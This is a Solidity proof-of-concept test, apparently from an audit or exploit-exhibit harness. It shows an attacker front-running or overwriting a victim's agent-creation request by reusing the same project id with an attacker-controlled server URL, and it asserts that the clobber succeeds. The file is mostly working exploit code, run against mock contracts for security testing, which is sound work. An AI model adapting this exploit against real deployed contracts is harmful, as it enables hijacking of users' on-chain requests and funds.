// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L07_r3 is ExhibitHarness {
    MockERC721 nft;

    function _setupNFT(address victim) private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
    }

    function _setupPayment(address attacker) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attacker, 100e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        _setupNFT(victim);
        _setupPayment(attacker);

        bytes32 pid = keccak256("victim-project");
        string memory prop = "base64Proposal";
        string memory url1 = "https://victim.example";
        string memory url2 = "https://attacker.example";

        vm.prank(victim);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, prop, workerAddress, url1, 1);
        assertTrue(req1 != bytes32(0), "victim request not created");

        // attacker attempts to clobber the same projectId with a different serverURL
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid, prop, workerAddress, url2, address(mockToken)
            )
        );
        assertTrue(ok, "attacker clobber failed");
    }
}
